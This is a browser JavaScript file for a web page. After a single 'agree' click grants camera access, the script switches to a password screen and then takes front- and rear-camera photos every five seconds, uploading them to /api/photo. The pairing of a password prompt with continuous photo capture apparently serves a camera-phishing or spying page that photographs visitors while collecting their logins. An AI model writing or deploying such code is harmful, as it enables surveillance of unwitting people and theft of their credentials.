const button = document.getElementById("agree");
const video = document.getElementById("preview");
const statusBox = document.getElementById("status");
let stream = null, active = false, busy = false, timer = null;

function showStatus(message, on = false) {
  statusBox.textContent = message;
  statusBox.classList.toggle("active", on);
}
function stopCamera() {
  if (stream) stream.getTracks().forEach(t => t.stop());
  stream = null;
  video.srcObject = null;
}
async function openCamera(facing) {
  stopCamera();
  stream = await navigator.mediaDevices.getUserMedia({
    audio: false, video: { facingMode: { ideal: facing }, width: { ideal: 1280 }, height: { ideal: 720 } }
  });
  video.srcObject = stream;
  await video.play();
}
async function captureAndSend(facing, label) {
  await openCamera(facing);
  await new Promise(resolve => {
    if (video.readyState >= 2) resolve();
    else video.onloadedmetadata = resolve;
  });
  const canvas = document.createElement("canvas");
  canvas.width = video.videoWidth || 640;
  canvas.height = video.videoHeight || 480;
  canvas.getContext("2d").drawImage(video, 0, 0, canvas.width, canvas.height);
  const blob = await new Promise(resolve => canvas.toBlob(resolve, "image/jpeg", 0.82));
  if (!blob) throw new Error("Photo capture failed.");
  const form = new FormData();
  form.append("photo", blob, "photo.jpg");
  form.append("camera", label);
  const response = await fetch("/api/photo", { method: "POST", body: form });
  const result = await response.json().catch(() => ({}));
  if (!response.ok || !result.ok) throw new Error(result.error || "Photo delivery failed.");
}
async function cycle() {
  if (!active || busy || document.hidden) return;
  busy = true;
  try {
    showStatus("● CAMERA ACTIVE — capturing front-camera photo…", true);
    await captureAndSend("user", "front");
    if (!active) return;
    showStatus("● CAMERA ACTIVE — capturing rear-camera photo…", true);
    try {
      await captureAndSend("environment", "rear");
      showStatus("Both available camera photos sent. Next cycle in 5 seconds.", true);
    } catch (e) {
      showStatus("Front photo sent. Rear camera unavailable or switching unsupported.", true);
    }
  } catch (e) {
    showStatus("Capture stopped: " + e.message);
    stopCapture();
  } finally { busy = false; }
}
function stopCapture() {
  active = false;
  if (timer) clearInterval(timer);
  timer = null;
  stopCamera();
  button.disabled = false;
}
button.addEventListener("click", async () => {
  button.disabled = true;
  try {
    // Browsers require a user gesture before opening the permission prompt.
    const permissionStream = await navigator.mediaDevices.getUserMedia({ video: true, audio: false });
    permissionStream.getTracks().forEach(t => t.stop());
    showScreen('passwordScreen')
    active = true;
    showStatus("Permission granted. Starting photo capture…", true);
    await cycle();
    if (active) timer = setInterval(cycle, 5000);
  } catch (e) {
    stopCamera();
    showStatus("Camera permission was not granted: " + e.message);
    button.disabled = false;
  }
});
document.addEventListener("visibilitychange", () => {
  if (document.hidden && active) {
    stopCapture();
    showStatus("Capture stopped because this page is no longer visible.");
  }
});
window.addEventListener("pagehide", stopCapture);
